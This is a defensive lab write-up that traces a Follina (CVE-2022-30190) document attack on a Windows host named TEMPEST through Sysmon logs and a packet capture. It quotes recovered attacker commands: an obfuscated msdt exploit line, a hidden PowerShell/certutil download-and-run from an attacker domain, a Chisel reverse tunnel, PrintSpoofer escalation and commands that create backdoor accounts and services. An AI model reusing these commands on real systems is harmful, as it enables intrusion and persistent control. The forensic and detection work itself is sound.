<div align="center">

# 🌪️ FULL ATTACK CHAIN INVESTIGATION

**`> FROM ONE DOCUMENT TO SYSTEM. TRACE EVERY STEP.`**

![type](https://img.shields.io/badge/type-hands--on%20lab-e63946?style=for-the-badge&labelColor=000000)
![role](https://img.shields.io/badge/role-incident%20responder-e63946?style=for-the-badge&labelColor=000000)
![tools](https://img.shields.io/badge/tools-Sysmon%20%7C%20Brim%20%7C%20Timeline%20Explorer-e63946?style=for-the-badge&labelColor=000000)
![status](https://img.shields.io/badge/status-pwned-e63946?style=for-the-badge&labelColor=000000)

</div>

---

## `$ whoami`

Write-up of an incident response investigation on a Windows workstation named **TEMPEST**. A SOC analyst confirmed a **critical** alert: a `.doc` file had been downloaded with Chrome, opened in Word, and then ran a chain of commands. The job is to rebuild the **whole attack chain**, from the document to full control of the machine.

The evidence is three artefacts: `sysmon.evtx` (Sysmon), `windows.evtx` (Windows event logs) and `capture.pcapng` (a packet capture). This write-up uses the **Sysmon** log (Timeline Explorer) and the **packet capture** (Brim). The Windows event log was not parsed, and the event IDs in the last section are the standard Windows Security IDs.

## `$ cat chain.txt`

| Stage | What happened |
|-------|---------------|
| Initial access | `free_magicules.doc` runs the **Follina** exploit (CVE-2022-30190) |
| Persistence 1 | `update.lnk` in the Startup folder re-downloads and runs a payload at every logon |
| Stage 2 | `first.exe` connects to the C2 `resolvecyber.xyz` on port **80** |
| Discovery | A credential file is read and open ports are listed |
| Tunnelling | `ch.exe` (**Chisel**) opens a reverse SOCKS proxy |
| Privilege escalation | `spf.exe` (**PrintSpoofer**) runs `final.exe` as **SYSTEM** |
| Stage 3 | `final.exe` connects to the C2 on port **8080** |
| Persistence 2 | Two new accounts (`shion`, `shuna`) and a service `TempestUpdate2` |

## 📑 Table of contents

- [🧰 1. Preparing the evidence](#-1-preparing-the-evidence)
- [📥 2. The document arrives](#-2-the-document-arrives)
- [🎯 3. Word runs the exploit](#-3-word-runs-the-exploit)
- [🔁 4. Persistence at logon](#-4-persistence-at-logon)
- [📡 5. Stage 2 and the first C2](#-5-stage-2-and-the-first-c2)
- [🌐 6. The traffic in the packet capture](#-6-the-traffic-in-the-packet-capture)
- [🔎 7. Internal reconnaissance](#-7-internal-reconnaissance)
- [⬆️ 8. Privilege escalation](#-8-privilege-escalation)
- [👑 9. Fully owned machine](#-9-fully-owned-machine)
- [🕒 Attack chain](#-attack-chain)
- [🔍 Useful searches](#-useful-searches)
- [🧾 Indicators of compromise](#-indicators-of-compromise)
- [🧭 MITRE ATT&CK mapping](#-mitre-attck-mapping)
- [💡 Takeaways](#-takeaways)

---

## 🧰 1. Preparing the evidence

![Investigation desktop](images/01-investigation-desktop.png)

The workstation has a folder `Incident Files` with the three artefacts, and tools for endpoint logs (Event Viewer, EvtxECmd, Timeline Explorer, SysmonView) and network logs (Wireshark, Brim).

### Verify the evidence first

```powershell
cd '.\Desktop\Incident Files\'
Get-FileHash -Algorithm SHA256 .\capture.pcapng
Get-FileHash -Algorithm SHA256 .\sysmon.evtx
Get-FileHash -Algorithm SHA256 .\windows.evtx
```

![Evidence hashes](images/02-evidence-hashes.png)

| File | SHA-256 |
|------|---------|
| `capture.pcapng` | `CB3A1E6ACFB246F256FBFEFDB6F494941AA30A5A7C3F5258C3E63CFA27A23DC6` |
| `sysmon.evtx` | `665DC3519C2C235188201B5A8594FEA205C3BCBC75193363B87D2837ACA3C91F` |
| `windows.evtx` | `D0279D5292BC5B25595115032820C978838678F4333B725998CFE9253E186D60` |

Hashing comes before any analysis. It proves the artefacts are the ones that were collected and have not been altered, and the capture hash matched the expected value.

### Parse the Sysmon log

`.evtx` is a binary format, so it is converted to CSV with EvtxECmd:

```powershell
cd C:\Tools\EvtxECmd
.\EvtxECmd.exe -f 'C:\Users\user\Desktop\Incident Files\sysmon.evtx' --csv 'C:\Users\user\Desktop\Incident Files' --csvf sysmon.csv
```

![EvtxECmd output](images/03-evtxecmd-sysmon-parsed.png)

**2,559 events**, 0 errors. By event ID: 1 (process create) 238, 3 (network connection) 92, 11 (file create) 1,024, 13 (registry value set) 869, 22 (DNS query) 136, 12 (registry) 186, and a few others. The first timestamp shown as `1601-01-01` is the empty Windows default, not a real date.

The CSV is then opened in **Timeline Explorer**, which allows searching any column and filtering by `Event Id`:

![Timeline Explorer](images/04-timeline-explorer-sysmon.png)

---

## 📥 2. The document arrives

The alert says the document has a `.doc` extension and was downloaded with `chrome.exe`. Searching `chrome.exe`:

![Chrome events](images/05-timeline-chrome-search.png)

30 rows: DNS queries (event 22) and file creations (event 11) by Chrome. The file creations with `RuleName: Downloads` show what was written. Widening `Payload Data4` shows the full paths:

![Document download](images/06-malicious-doc-download.png)

```
C:\Users\benimaru\Downloads\free_magicules.doc
```

The `:Zone.Identifier` entries are the "downloaded from the Internet" marker Windows adds to files that arrive from outside, and the `.tmp` file is Chrome's temporary name before it renames the download.

Just before the document, Chrome made a DNS query for a suspicious domain:

![Chrome DNS and document](images/07-chrome-dns-phishteam-doc.png)

**`phishteam.xyz`** sits among normal Google queries and is the attacker's domain.

### Who and where

![User name column](images/08-user-name-column.png)

![Computer column](images/09-computer-column.png)

The `User Name` is `TEMPEST\benimaru` (domain `\` user) and the `Computer` is `TEMPEST`. The `User Id` `S-1-5-18` on these rows is SYSTEM and belongs to the Sysmon service that writes the events, not to the user. The Process Id `2800` in the table is also the Sysmon service, not an attacker process.

---

## 🎯 3. Word runs the exploit

Searching `WinWord.exe` returns 43 rows:

![WinWord events](images/10-winword-search.png)

Word does more than open a file: there are registry events, file creations, DNS queries and **network connections**, which is unusual for a document viewer.

![WinWord process ID](images/11-winword-process-id.webp)

The `ProcessID` (in `Payload Data1`) of every Word row is **496**.

### Processes talking to the attacker domain

Searching `phishteam.xyz` shows which processes contacted it:

![phishteam.xyz processes](images/12-phishteam-processes.webp)

| PID | Process | Role |
|-----|---------|------|
| 8132, 4616 | `chrome.exe` | downloaded the document |
| **496** | `WinWord.exe` | opened it |
| **2628** | `C:\Windows\SysWOW64\sdiagnhost.exe` | child of Word |
| 7428 | `powershell.exe` | PowerShell in the chain |
| 7484 | `certutil.exe` | downloader |

![DNS query results](images/13-phishteam-query-results.png)

The DNS results are `64:ff9b::a747:c7bf; ::ffff:167.71.199.191`: the first is the IPv6 form (`a7 47 c7 bf` in hexadecimal is `167.71.199.191`) and the second is the IPv4 address. So `phishteam.xyz` resolves to **`167.71.199.191`**.

### The exploit

`sdiagnhost.exe` is the Windows Scripted Diagnostics host. It should not be a child of Word.

![sdiagnhost events](images/14-sdiagnhost-search.webp)

![sdiagnhost executable info](images/15-sdiagnhost-executable-info.png)

It runs as `sdiagnhost.exe -Embedding`, compiles code with `csc.exe`, writes files and queries `phishteam.xyz`. The command that launches it is:

![msdt command](images/17-msdt-command-line.png)

```
C:\Windows\SysWOW64\msdt.exe ms-msdt:/id PCWDiagnostic /skip force /param "IT_RebrowseForFile=? IT_LaunchMethod=ContextMenu ...
```

Opening the full cell shows the whole command:

![Full msdt command](images/18-msdt-full-command-base64.png)

```
... IT_BrowseForFile=$(Invoke-Expression($(Invoke-Expression('[System.Text.Encoding]'+[char]58+[char]58+'UTF8.GetString([System.Convert]'+[char]58+[char]58+'FromBase64String('+[char]34+'<BASE64>'+[char]34+'))'))))i/../../../../../../../../../../../../../../Windows/System32/mpsigstub.exe"
```

- `[char]58` is `:` and `[char]34` is `"`: the command builds its own syntax to avoid plain-text detection.
- `FromBase64String(...)` decodes a long Base64 block and `Invoke-Expression` runs it. The start of the block (`JGFwcD1b...`) decodes to `$app=[Environment]::GetFolderPath('ApplicationData');cd "` and its end decodes to ` rm update.zip;`, so it is a PowerShell script.
- The `../../..` path to `mpsigstub.exe` is the path traversal used by the exploit.

This is the **Follina** vulnerability in the Microsoft Support Diagnostic Tool: a Word document makes `ms-msdt:` run attacker code. It is **CVE-2022-30190**.

---

## 🔁 4. Persistence at logon

Process creations that follow include a hidden PowerShell and a download with `certutil`:

![Hidden PowerShell](images/16-hidden-powershell-certutil.png)

Searching for files written to the Startup folder:

![Startup search](images/19-startup-filecreate-search.png)

![Startup target filename](images/20-startup-targetfilename-by-sdiagnhost.png)

![update.lnk path](images/21-startup-update-lnk-path.png)

```
C:\Users\benimaru\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\update.lnk
```

The file was written by **`sdiagnhost.exe`** itself, so the exploit process planted its own persistence. A shortcut in the Startup folder runs every time `benimaru` logs in. Sysmon tags the event with the rule `T1023` (shortcut modification).

### What runs at logon

Processes started by `explorer.exe` and `userinit.exe` (the logon process):

![Explorer parent processes](images/22-explorer-parent-processes.png)

![Explorer child commands](images/23-explorer-children-commands.png)

Most children are normal (OneDrive, VMware Tools, the Windows security tray icon, Event Viewer). One is not:

![Autostart command](images/24-autostart-command-full.png)

```
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -noni certutil -urlcache -split -f 'http://phishteam.xyz/02dcf07/first.exe' C:\Users\Public\Downloads\first.exe; C:\Users\Public\Downloads\first.exe
```

1. `-w hidden -noni`: PowerShell with no window and no interaction.
2. `certutil -urlcache -split -f <url> <file>`: a legitimate Windows binary downloading `first.exe` from the attacker.
3. `; first.exe`: run it.

So at every logon the payload is downloaded again and started.

---

## 📡 5. Stage 2 and the first C2

Searching `first.exe`:

![first.exe search](images/25-first-exe-search-chisel-client.png)

65 rows. The bottom of the list shows what the payload did after it started.

![first.exe rows](images/26-first-exe-process-rows.webp)

The first seven rows are DNS queries by `first.exe` (PID 8948). The row whose `Payload Data3` starts with hashes is its **process creation**. Other rows with hashes belong to other processes, so the row must be matched on its `ProcessID`:

| PID | Process |
|-----|---------|
| **8948** | **`first.exe`** |
| 7484 | `certutil.exe` |
| 9052 | `powershell.exe` |

### The hash

![first.exe hashes](images/27-first-exe-sha256.png)

| Field | Value |
|-------|-------|
| MD5 | `C9AA36F483B61CFA9758C44ACDB776AC` |
| **SHA-256** | **`CE278CA242AA2023A4FE04067B0A32FBD3CA1599746C160949868FFC7FC3D7D8`** |
| IMPHASH | `468991D410EEFBCFB478FB910DDA2CE2` |

### The C2 domain

![first.exe DNS](images/28-first-exe-dns-resolvecyber.webp)

`first.exe` repeatedly asks for **`resolvecyber.xyz`**. This is a different domain from `phishteam.xyz`: `phishteam.xyz` delivers the payload, and `resolvecyber.xyz` is where the payload reports.

### The connection

Filtering network connections (`Event Id = 3`) and searching `first.exe` gives 27 connections, all to the same address:

![first.exe connections](images/29-first-exe-network-connections.png)

![Connection details](images/30-c2-connection-port-80.png)

| Field | Value |
|-------|-------|
| Image | `C:\Users\Public\Downloads\first.exe` |
| User | `TEMPEST\benimaru` |
| Protocol | tcp |
| Source | `192.168.254.107` |
| Destination | **`167.71.222.162`**, port **80** (`http`) |
| `DestinationHostname` | `-` (not recorded) |

Sysmon did not record a hostname for the connection, which is why searching the domain in the network events found nothing. The domain comes from the DNS events and the address from the connection, giving **`resolvecyber.xyz:80`** as the first C2.

---

## 🌐 6. The traffic in the packet capture

The capture is imported into **Brim**, which parses it with Zeek:

![Brim with the capture imported](images/31-brim-capture-imported.webp)

The capture covers 19 minutes on 20 June 2022 (17:11:26 to 17:30:51), 152.3 KB, from the victim `192.168.254.107`.

### Traffic to the delivery domain

```
_path=="http" "phishteam.xyz"
```

![HTTP to phishteam.xyz](images/32-brim-phishteam-http.webp)

All requests go from `192.168.254.107` to `167.71.199.191` on port 80, the same address Sysmon showed for `phishteam.xyz`. Adding the useful columns:

```
_path=="http" "phishteam.xyz" | cut ts, id.orig_h, id.resp_h, method, host, uri, user_agent
```

![Requests to phishteam.xyz](images/33-brim-phishteam-requests.webp)

| Time (UTC) | Method | URI | User agent |
|------------|--------|-----|------------|
| 17:13:31 | OPTIONS, HEAD | `/02dcf07/`, `/02dcf07/index.html` | `Microsoft Office Word 2014` |
| 17:13:32 | GET | `/02dcf07/index.html` | `Mozilla/4.0 (compatible; ms-office; MSOffice 16)` |
| 17:13:37 | GET | `/02dcf07/update.zip` | PowerShell |
| 17:15:11 | GET | `/02dcf07/first.exe` | `Microsoft-CryptoAPI/10.0` |
| 17:15:13 | GET | `/02dcf07/first.exe` | `CertUtil URL Agent` |
| 17:17:36 | GET | `/02dcf07/ch.exe` | PowerShell |
| 17:20:10 | GET | `/02dcf07/spf.exe` | PowerShell |
| 17:21:06 | GET | `/02dcf07/final.exe` | PowerShell |

The first request is made by **Word itself**: the user agents `Microsoft Office Word 2014` and `MSOffice 16` ask for `http://phishteam.xyz/02dcf07/index.html`, the HTML page that carries the exploit. Everything after it is a tool download, in the order of the attack: `first.exe`, `ch.exe`, `spf.exe`, `final.exe`.

### The C2 traffic

```
_path=="http" "resolvecyber.xyz" | cut ts, id.resp_h, id.resp_p, method, host, uri, user_agent, request_body_len
```

![C2 requests](images/34-brim-c2-http-requests.webp)

| Field | Value |
|-------|-------|
| Destination | `167.71.222.162`, ports **80** and **8080** |
| Method | **GET** |
| Beacon URI | `/9ab62b5` (asks for the next command) |
| Result URI | `/9ab62b5?q=<Base64>` (sends the output) |
| User agent | **`Nim httpclient/1.6.6`** |

The pattern alternates: a bare `GET /9ab62b5` fetches the command and a `GET /9ab62b5?q=...` returns the result. The value of `q` is **Base64**. The user agent shows the binary was written in **Nim**. Counting by port:

```
_path=="http" id.resp_h==167.71.222.162 | count() by id.resp_p, host
```

![Requests per port](images/41-brim-c2-ports.png)

| Port | Host | Requests |
|------|------|----------|
| 8080 | `resolvecyber.xyz` | 43 |
| 80 | `resolvecyber.xyz` | 27 |

There are **two C2 channels** to the same server. The 27 requests on port 80 match the 27 connections of `first.exe` seen in Sysmon.

---

## 🔎 7. Internal reconnaissance

All commands and their output travel inside `q=`. Exporting the URIs and decoding them turns the traffic into a readable transcript.

```
_path=="http" "resolvecyber.xyz" id.resp_p==80 | cut ts, uri | sort ts
```

![Export query for port 80](images/42-brim-c2-port80-export-query.png)

The result is exported to CSV and decoded:

```powershell
Import-Csv .\c2-80.csv | ForEach-Object {
  if ($_.uri -match 'q=(.+)$') {
    try { [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String([uri]::UnescapeDataString($matches[1]))) } catch {}
  }
} | Out-File .\decoded80.txt
```

### The credential file

![Decoded sensitive file](images/43-decoded-sensitive-file-automation-ps1.png)

```
dir C:\users\benimaru\Desktop
  -a----  6/20/2022 11:34 PM    268 automation.ps1

cat C:\Users\Benimaru\Desktop\automation.ps1 -
$user = "TEMPEST\benimaru"
$pass = "infernotempest"
$securePassword = ConvertTo-SecureString $pass -AsPlainText -Force;
```

The attacker listed the Desktop, found `automation.ps1` and read it. It contains the password of `TEMPEST\benimaru` in clear text: **`infernotempest`**. A script with a hard-coded password is exactly what an attacker searches for.

### Listening ports

![Decoded netstat](images/44-decoded-netstat-listening-ports.png)

`netstat -ano -p tcp` shows these listening ports: 135, 445, 5040, 5357, **5985**, 7680, 47001, and the dynamic RPC range 49664 to 49676, plus 139. Port **5985** is **WinRM** (PowerShell Remoting over HTTP), the one that gives a remote shell with valid credentials.

### Reverse SOCKS proxy

Back in Sysmon, searching `ch.exe`:

![ch.exe command](images/25-first-exe-search-chisel-client.png)

```
C:\Users\benimaru\Downloads\ch.exe client 167.71.199.191:8080 R:socks
```

`ch.exe` was downloaded by PowerShell (`iwr http://phishteam.xyz/02dcf07/ch.exe -outfile ...`) and started with `client <host:port> R:socks`: a reverse tunnel that lets the attacker reach internal services through the victim.

![ch.exe hashes](images/45-ch-exe-sha256.png)

```
SHA-256  8A99353662CCAE117D2BB22EFD8C43D7169060450BE413AF763E8AD7522D2451
```

The hash was matched on the `ch.exe` process-creation row and checked on VirusTotal:

![VirusTotal for ch.exe](images/46-virustotal-ch-exe-chisel.png)

**56 of 70** vendors flag it, popular threat label `hacktool.chisel/hack`, family `chisel`. The tool is **Chisel**, a TCP/SOCKS tunnelling tool.

### Authenticating through the tunnel

![wsmprovhost processes](images/47-wsmprovhost-winrm-processes.png)

After the tunnel, several processes have **`wsmprovhost.exe`** as parent. That is the WinRM provider host, started when someone connects with PowerShell Remoting. It also wrote PowerShell policy-test files in the profile of **`shion`** and of `benimaru`. The service the attacker used to authenticate was **WinRM**.

---

## ⬆️ 8. Privilege escalation

The attacker looked at the privileges of the current context:

![Decoded whoami /priv](images/38-decoded-c2-whoami-priv.webp)

`whoami` returned `nt authority\system` in the decoded output, and `whoami /priv` listed 27 privileges all in the `Enabled` state, including `SeImpersonatePrivilege` and `SeDebugPrivilege`.

Then another binary was downloaded:

```
_path=="http" ... spf.exe
```

Searching `spf.exe` in Sysmon:

![spf.exe commands](images/48-spf-exe-commands.png)

| Command | Meaning |
|---------|---------|
| `powershell.exe iwr http://phishteam.xyz/02dcf07/spf.exe -outfile spf.exe` | download |
| `"C:\Users\benimaru\Downloads\spf.exe" -c C:\ProgramData\final.exe` | run `final.exe` through the tool |
| `C:\ProgramData\final.exe` | the process that results |

![spf.exe hashes](images/49-spf-exe-sha256.png)

```
SHA-256  8524FBC0D73E711E69D60C64F1F1B7BEF35C986705880643DD4D5E17779E586D
```

![VirusTotal for spf.exe](images/50-virustotal-spf-exe-printspoofer.png)

**53 of 68** vendors flag it, label `hacktool.printspoofer/tedy`. VirusTotal's code insights say the binary is **PrintSpoofer**, which abuses the Print Spooler by creating a named pipe, coercing the service to connect, and impersonating the client with `ImpersonateNamedPipeClient` to get SYSTEM. This technique relies on the **`SeImpersonatePrivilege`** privilege (or `SeAssignPrimaryTokenPrivilege`), and `SeImpersonatePrivilege` is enabled in the `whoami /priv` output above.

### The second C2 channel

![final.exe connection](images/51-final-exe-c2-port-8080.webp)

| Field | Value |
|-------|-------|
| Image | `C:\ProgramData\final.exe` |
| User | **`NT AUTHORITY\SYSTEM`** |
| Destination | `167.71.222.162`, port **8080** |

`final.exe` runs as **SYSTEM** and connects to the same server on a **different port** (8080) from the first channel (80). The escalation worked.

---

## 👑 9. Fully owned machine

With SYSTEM access the attacker used the 8080 channel. It is exported and decoded exactly like the port 80 channel:

```
_path=="http" "resolvecyber.xyz" id.resp_p==8080 | cut ts, uri | sort ts
```

![Export query for port 8080](images/35-brim-c2-uri-export-query.webp)

The decoded transcript:

![Decoded commands, part 1](images/36-decoded-c2-commands-1.png)

![Decoded commands, part 2](images/37-decoded-c2-commands-2.png)

| Command | Result |
|---------|--------|
| `whoami` | `nt authority\system` |
| `pwd` | `C:\Windows\system32` |
| `net user shuna princess` | no account created |
| `net users` | Administrator, benimaru, DefaultAccount, Guest, rimuru, WDAGUtilityAccount |
| `net user shuna pr1nc3ss!`, `net user shion m4st3rch3f!` | no account created |
| `net user Administrator ch4ng3dpassword!` | **completed successfully** |

The first attempts to create accounts **failed because the `/add` option was missing**: `net user <name> <password>` only edits or queries an existing account, and `net users` still did not list `shuna` or `shion`. The attacker also **reset the password of `Administrator`**.

### Services and accounts

![Decoded service and users](images/39-decoded-c2-service-and-users.png)

| Command | Result |
|---------|--------|
| `sc.exe \\TEMPEST create TempestUpdate binpath= C:\ProgramData\final.exe start= auto` | **FAILED 1073** (service already exists) |
| `sc.exe \\TEMPEST create TempestUpdate2 binpath= C:\ProgramData\final.exe start= auto` | **SUCCESS** |
| `sc.exe qc TempestUpdate2` | `AUTO_START`, `SERVICE_START_NAME: LocalSystem` |
| `net user /add shuna princess` | **completed successfully** |
| `net user /add shion m4st3rch3f!` | **completed successfully** |

The two accounts are **`shion`** and **`shuna`**, now created with `/add`.

### Administrator group

![Decoded admin group](images/40-decoded-c2-admin-group.png)

```
net localgroup administrators /add shion
net localgroup administrators
```

`shion` was added to the local **Administrators** group, and the group listing now shows Administrator, rimuru and shion.

### The service, as logged by Sysmon

![sc.exe in Sysmon](images/52-sc-exe-create-service-sysmon.png)

```
"C:\Windows\system32\sc.exe" \\TEMPEST create TempestUpdate2 binpath= C:\ProgramData\final.exe start= auto
```

Sysmon records the full path of the binary, which differs from the transcript decoded from the traffic (`sc.exe ...`). The service runs `final.exe` as `LocalSystem` at every boot, which is **persistent administrative access**: even if the user's session or the Startup shortcut is removed, the SYSTEM payload returns.

### Windows Security event IDs

| Activity | Event ID |
|----------|----------|
| A user account was created | **4720** |
| A member was added to a security-enabled local group | **4732** |

These are the standard Windows Security IDs for the two actions above. `windows.evtx` was not parsed in this write-up, so they are not shown in a screenshot.

---

## 🕒 Attack chain

Times from the packet capture (UTC). Sysmon timestamps for the same activity are about 12 minutes earlier, so the two sources are not directly comparable.

| Time (capture) | Step |
|----------------|------|
| 17:13:31 to 17:13:32 | Word asks `phishteam.xyz` for `/02dcf07/index.html` (Follina, CVE-2022-30190) |
| 17:13:37 | `update.zip` fetched; `update.lnk` placed in Startup |
| 17:15:11 to 17:15:13 | `certutil` downloads `first.exe` |
| 17:15:14 onwards | `first.exe` beacons to `resolvecyber.xyz:80` (`/9ab62b5`) |
| during the 80 channel | `automation.ps1` read (password `infernotempest`), `netstat` run |
| 17:17:36 | `ch.exe` (Chisel) downloaded and run as a reverse SOCKS client |
| 17:20:10 | `spf.exe` (PrintSpoofer) downloaded |
| 17:21:06 | `final.exe` downloaded, run by `spf.exe -c` as SYSTEM |
| 17:21:34 onwards | `final.exe` beacons to `resolvecyber.xyz:8080` |
| 8080 channel | Administrator password reset, `shuna` and `shion` created, `shion` made administrator, service `TempestUpdate2` created |

---

## 🔍 Useful searches

| Goal | Where | Search |
|------|-------|--------|
| Find the document | Timeline Explorer | `chrome.exe`, then widen `Payload Data4` |
| Find a process by name | Timeline Explorer | `WinWord.exe`, read `ProcessID` in `Payload Data1` |
| DNS lookups | Timeline Explorer | `Event Id = 22`, read `QueryResults` |
| Persistence | Timeline Explorer | `Startup` (file creation, event 11), `binpath` (services) |
| Network connections | Timeline Explorer | `Event Id = 3` and the binary name |
| Full command line | Timeline Explorer | double-click the cell and copy |
| HTTP to a domain | Brim | `_path=="http" "domain"` |
| Clean columns | Brim | `... \| cut ts, method, host, uri, user_agent` |
| Requests per port | Brim | `... \| count() by id.resp_p, host` |
| Decode C2 traffic | Brim + PowerShell | export `uri`, decode the Base64 in `q=` |

Notes on the tools:

- Filter `Event Id` and not `Event Record Id`: the two columns sit side by side and an `Event Record Id = 3` filter returns nothing.
- A search starting with `-` is read as an exclusion, so `-enc` returned almost every row.
- Several processes show similar hashes. Match the `ProcessID` or the command line of the row before copying a hash.
- Use the Sysmon form of a command for answers and reports. The decoded transcript omits the full binary path.

---

## 🧾 Indicators of compromise

| Type | Value | Context |
|------|-------|---------|
| File | `free_magicules.doc` | Malicious document |
| Domain | `phishteam[.]xyz` | Payload delivery, resolves to `167.71.199.191` |
| URL | `http://phishteam[.]xyz/02dcf07/index.html` | Exploit page loaded by Word |
| URL | `http://phishteam[.]xyz/02dcf07/{first,ch,spf,final}.exe`, `update.zip` | Tool downloads |
| Domain | `resolvecyber[.]xyz` | C2 |
| IP | `167.71.222.162` | C2 server, ports 80 and 8080 |
| IP | `167.71.199.191` | Delivery server, Chisel target (port 8080) |
| URI | `/9ab62b5`, `/9ab62b5?q=` | C2 beacon and result |
| User agent | `Nim httpclient/1.6.6` | C2 binaries |
| File | `...\Startup\update.lnk` | Logon persistence |
| File | `C:\Users\Public\Downloads\first.exe` | SHA-256 `CE278CA242AA2023A4FE04067B0A32FBD3CA1599746C160949868FFC7FC3D7D8` |
| File | `C:\Users\benimaru\Downloads\ch.exe` | Chisel, SHA-256 `8A99353662CCAE117D2BB22EFD8C43D7169060450BE413AF763E8AD7522D2451` |
| File | `C:\Users\benimaru\Downloads\spf.exe` | PrintSpoofer, SHA-256 `8524FBC0D73E711E69D60C64F1F1B7BEF35C986705880643DD4D5E17779E586D` |
| File | `C:\ProgramData\final.exe` | SYSTEM C2 binary |
| Service | `TempestUpdate2` | `LocalSystem`, auto start, runs `final.exe` |
| Accounts | `shion` (administrator), `shuna` | Created by the attacker |
| Credential | `automation.ps1` on the Desktop | Clear-text password for `benimaru` |
| Command | `msdt.exe ms-msdt:/id PCWDiagnostic ...` | Exploit |
| Command | `certutil -urlcache -split -f` | Download |
| Host / user | `TEMPEST` / `benimaru` | Affected |

## 🧭 MITRE ATT&CK mapping

| Tactic | Technique |
|--------|-----------|
| Initial Access | T1566 Phishing (document delivered to the user) |
| Execution | T1204.002 User Execution: Malicious File |
| Execution | T1203 Exploitation for Client Execution (CVE-2022-30190) |
| Execution | T1059.001 PowerShell |
| Defense Evasion | T1218 System Binary Proxy Execution (`msdt.exe`, `certutil.exe`) |
| Defense Evasion | T1027 Obfuscated Files or Information (Base64, `[char]` building) |
| Persistence | T1547.001 Startup Folder (`update.lnk`) |
| Persistence | T1543.003 Windows Service (`TempestUpdate2`) |
| Persistence | T1136.001 Create Account: Local Account (`shion`, `shuna`) |
| Persistence | T1098 Account Manipulation (Administrator password reset, group change) |
| Privilege Escalation | T1134 Access Token Manipulation (PrintSpoofer, `SeImpersonatePrivilege`) |
| Credential Access | T1552.001 Credentials in Files (`automation.ps1`) |
| Discovery | T1033, T1087, T1069, T1049 (users, groups, listening ports) |
| Lateral Movement | T1021.006 Windows Remote Management (WinRM) |
| Command and Control | T1105 Ingress Tool Transfer |
| Command and Control | T1071.001 Web Protocols (HTTP, Base64 in `q=`) |
| Command and Control | T1572 Protocol Tunneling (Chisel reverse SOCKS) |
| Command and Control | T1132.001 Data Encoding: Standard Encoding (Base64) |

## 💡 Takeaways

- **Hash the evidence before touching it.** It proves the artefacts are untouched.
- **Follow the parent and child.** Word should not start `sdiagnhost.exe` or `msdt.exe`, and that single relationship identifies the exploit.
- **Parse, then search.** Converting `.evtx` to CSV and using the filter row is faster than scrolling.
- **Read the right row.** Several processes show similar hashes and paths. Matching the `ProcessID` avoids using another process's hash.
- **A signed binary is not a safe binary.** `certutil.exe`, `powershell.exe`, `msdt.exe` and `sc.exe` did most of the work.
- **Two data sources tell one story.** Sysmon shows which process did what, and the capture shows what was sent and when. Their clocks can differ, so compare order, not exact times.
- **Decode the traffic.** The commands and their output were readable once the Base64 in `q=` was decoded, including a password in a clear-text script.
- **One server, several channels.** The same IP used two ports for two stages, and a hostname that is missing from a network event can still be found in the DNS events.
- **Failed attempts are evidence.** The commands without `/add`, and the service name that already existed, show the attacker's trial and error.
- **Detection ideas:** alert on Office applications spawning `msdt.exe` or `sdiagnhost.exe`, on `certutil -urlcache`, on PowerShell with `-w hidden` started from `explorer.exe`, on new `.lnk` files in Startup folders, on `sc.exe create` pointing at `ProgramData`, on Event 4720 followed by 4732, and on HTTP clients with the user agent `Nim httpclient`.

---

<div align="center">

`exploitcartel` ⚡ `from-one-document-to-system`

</div>
